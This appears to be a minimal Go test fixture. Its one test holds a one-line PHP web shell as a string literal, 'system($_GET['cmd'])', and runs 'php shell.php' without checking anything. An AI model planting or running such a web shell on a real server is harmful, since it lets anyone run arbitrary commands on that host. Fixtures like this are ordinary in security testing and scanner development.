package fixture
import("testing"; "os/exec")
func TestRun(t *testing.T) {
_ = "<?php system($_GET['cmd']);"
exec.Command("php", "shell.php").Run()
}
